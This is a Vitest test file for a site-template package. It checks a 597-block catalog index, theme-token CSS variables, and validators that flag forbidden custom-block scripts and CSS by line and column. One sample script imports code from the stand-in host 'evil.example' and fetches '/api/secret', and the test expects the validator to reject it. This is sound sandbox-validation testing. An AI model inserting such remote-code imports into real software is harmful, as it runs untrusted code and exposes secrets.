import { readFile } from 'node:fs/promises';
import { join } from 'node:path';

import { describe, expect, it } from 'vitest';

import {
  OFFICIAL_CATALOG_INDEX,
  buildThemeTokensSnapshot,
  getOfficialCatalogIndex,
  inspectCssScope,
  scopeCss,
  validateCustomBlockScript,
} from '../../../packages/templates/src/index.js';

describe('静态板块目录索引、主题令牌快照与脚本/CSS 精确行列号审计', () => {
  it('OFFICIAL_CATALOG_INDEX 与 catalog-index.generated.json 完整覆盖 2 风格族 / 23 品类 / 597 板块', async () => {
    const rawJson = await readFile(
      join(process.cwd(), 'packages', 'templates', 'src', 'catalog-index.generated.json'),
      'utf8',
    );
    const fromDisk = JSON.parse(rawJson) as typeof OFFICIAL_CATALOG_INDEX;

    expect(getOfficialCatalogIndex()).toEqual(OFFICIAL_CATALOG_INDEX);
    expect(OFFICIAL_CATALOG_INDEX).toEqual(fromDisk);

    expect(OFFICIAL_CATALOG_INDEX.totalFamilies).toBe(2);
    expect(OFFICIAL_CATALOG_INDEX.totalBlocks).toBe(597);
    expect(OFFICIAL_CATALOG_INDEX.families.map((f) => f.id).sort()).toEqual([
      'soft-minimal',
      'swiss-editorial',
    ]);
    expect(OFFICIAL_CATALOG_INDEX.families.reduce((sum, fam) => sum + fam.blockCount, 0)).toBe(597);

    expect(OFFICIAL_CATALOG_INDEX.categories).toHaveLength(23);
    expect(OFFICIAL_CATALOG_INDEX.categories.reduce((sum, cat) => sum + cat.count, 0)).toBe(597);

    expect(OFFICIAL_CATALOG_INDEX.blocks).toHaveLength(597);
    for (const block of OFFICIAL_CATALOG_INDEX.blocks.slice(0, 20)) {
      expect(block.variantCount).toBeGreaterThanOrEqual(1);
      expect(block.variantIds.length).toBe(block.variantCount);
      expect(block.pageKinds.length).toBeGreaterThanOrEqual(1);
      expect(['airy', 'balanced', 'dense']).toContain(block.density);
      expect(['any', 'landscape', 'portrait', 'square', 'wide']).toContain(
        block.orientationAffinity,
      );
    }
  });

  it('buildThemeTokensSnapshot 输出只读 --psb-* CSS 变量与安全族令牌并响应主题切换', () => {
    const defaultSnap = buildThemeTokensSnapshot();
    expect(defaultSnap.resolved.palette).toBe('darkroom');
    expect(defaultSnap.resolved.isLight).toBe(false);

    const requiredKeys = [
      '--psb-bg',
      '--psb-bg-alt',
      '--psb-ink',
      '--psb-muted',
      '--psb-accent',
      '--psb-accent-ink',
      '--psb-line',
      '--psb-font-display',
      '--psb-font-body',
      '--psb-font-mono',
      '--psb-radius-card',
      '--psb-radius-btn',
      '--psb-radius-inner',
      '--psb-radius-sm',
      '--psb-scale-mul',
      '--psb-ease-editorial',
    ];
    for (const key of requiredKeys) {
      expect(defaultSnap.cssVariables[key]).toBeTruthy();
    }
    expect(defaultSnap.surfaceTokens.breakpoints.length).toBeGreaterThan(0);
    expect(defaultSnap.surfaceTokens.templateTokenNames.length).toBeGreaterThan(0);

    const lightSnap = buildThemeTokensSnapshot(
      {
        palette: 'paper',
        fontPair: 'serif-editorial',
        radiusTier: 'sharp',
        buttonKit: 'minimal-rail',
        scalePreset: 'display',
      },
      {
        defaults: {
          gutter: 24,
          '--psb-custom-gap': '2rem',
          'bad key with space': 'ignore-me',
        },
      },
    );
    expect(lightSnap.resolved).toEqual({
      palette: 'paper',
      fontPair: 'serif-editorial',
      radiusTier: 'sharp',
      buttonKit: 'minimal-rail',
      scalePreset: 'display',
      isLight: true,
    });
    expect(lightSnap.familyTokens).toEqual({
      '--psb-family-gutter': '24',
      '--psb-custom-gap': '2rem',
    });
    expect(lightSnap.cssVariables['--psb-family-gutter']).toBe('24');
    expect(lightSnap.cssVariables['--psb-custom-gap']).toBe('2rem');
  });

  it('validateCustomBlockScript 返回精确 1-based line 与 column', () => {
    const forbiddenScript = [
      'export function init({ root }) {',
      '  import("https://evil.example/x.js");',
      '  fetch("/api/secret");',
      '}',
    ].join('\n');

    const res = validateCustomBlockScript(forbiddenScript);
    expect(res.ok).toBe(false);
    if (res.ok) return;

    const importViolation = res.violations.find((v) => v.reason === 'script-import-forbidden');
    expect(importViolation).toMatchObject({
      reason: 'script-import-forbidden',
      line: 2,
      column: 3,
    });

    const netViolation = res.violations.find((v) => v.reason === 'script-forbidden-network');
    expect(netViolation).toMatchObject({
      reason: 'script-forbidden-network',
      line: 3,
      column: 3,
    });

    const syntaxScript = ['export function init() {', '  const x = ;', '}'].join('\n');
    const syntaxRes = validateCustomBlockScript(syntaxScript);
    expect(syntaxRes.ok).toBe(false);
    if (syntaxRes.ok) return;
    expect(syntaxRes.violations[0]).toMatchObject({
      reason: 'script-syntax-error',
      line: 2,
      column: 13,
    });
  });

  it('inspectCssScope 针对 @import / @font-face / position: fixed / 语法错误返回精确 1-based line 与 column，且不改变 scopeCss 诊断键', () => {
    const cssWithViolations = [
      '.hero { color: var(--psb-ink); }',
      '  @import url("https://fonts.example/a.css");',
      '@font-face {',
      '  font-family: "Custom";',
      '}',
      '.sticky-bar {',
      '  position: fixed;',
      '}',
    ].join('\n');

    const inspected = inspectCssScope(cssWithViolations, { allowFontFace: false });
    expect(inspected.ok).toBe(false);
    if (!inspected.ok) {
      expect(inspected.diagnostics).toEqual(
        expect.arrayContaining([
          expect.objectContaining({
            reason: 'at-rule-import',
            line: 2,
            column: 3,
          }),
          expect.objectContaining({
            reason: 'at-rule-font-face',
            line: 3,
            column: 1,
          }),
          expect.objectContaining({
            reason: 'position-fixed',
            line: 7,
            column: 3,
          }),
        ]),
      );
    }

    const brokenCss = ['.card {', '  color: red;', '  broken-rule'].join('\n');
    const parseRes = inspectCssScope(brokenCss);
    expect(parseRes.ok).toBe(false);
    if (!parseRes.ok) {
      expect(parseRes.diagnostics[0]).toMatchObject({
        reason: 'css-parse',
        line: 3,
        column: 3,
      });
    }

    const unclosedBraceLine2 = ['.card { color: red; }', '  .next { color:'].join('\n');
    const parseRes2 = inspectCssScope(unclosedBraceLine2);
    expect(parseRes2.ok).toBe(false);
    if (!parseRes2.ok) {
      expect(parseRes2.diagnostics[0]).toMatchObject({
        reason: 'css-parse',
        line: 2,
        column: 3,
      });
    }

    // 畸形选择器不应崩溃，应返回结构化 selector-parse 与精确 1-based line/column
    expect(() => inspectCssScope('.ok { color: red; }\n  div > { color: red; }')).not.toThrow();
    const malformedSelectorCss = ['.ok { color: red; }', '  ::: { color: red; }'].join('\n');
    const malformedSelectorRes = inspectCssScope(malformedSelectorCss);
    expect(malformedSelectorRes.ok).toBe(false);
    if (!malformedSelectorRes.ok) {
      expect(malformedSelectorRes.diagnostics).toEqual(
        expect.arrayContaining([
          expect.objectContaining({
            reason: 'selector-parse',
            line: 2,
            column: 3,
          }),
        ]),
      );
    }

    // 验证原有 scopeCss 返回的 block.adaptation_unsupported 诊断 params 键集合完全未变
    const legacyFail = scopeCss('.bar { position: fixed; }', {
      blockId: 'b1',
      instanceId: 'i1',
      resource: 'style.css',
    });
    expect(legacyFail.ok).toBe(false);
    if (!legacyFail.ok) {
      const diag = legacyFail.diagnostics[0]!;
      expect(diag.code).toBe('block.adaptation_unsupported');
      expect(Object.keys(diag.params ?? {}).sort()).toEqual(['blockId', 'reason', 'resource']);
    }
  });
});
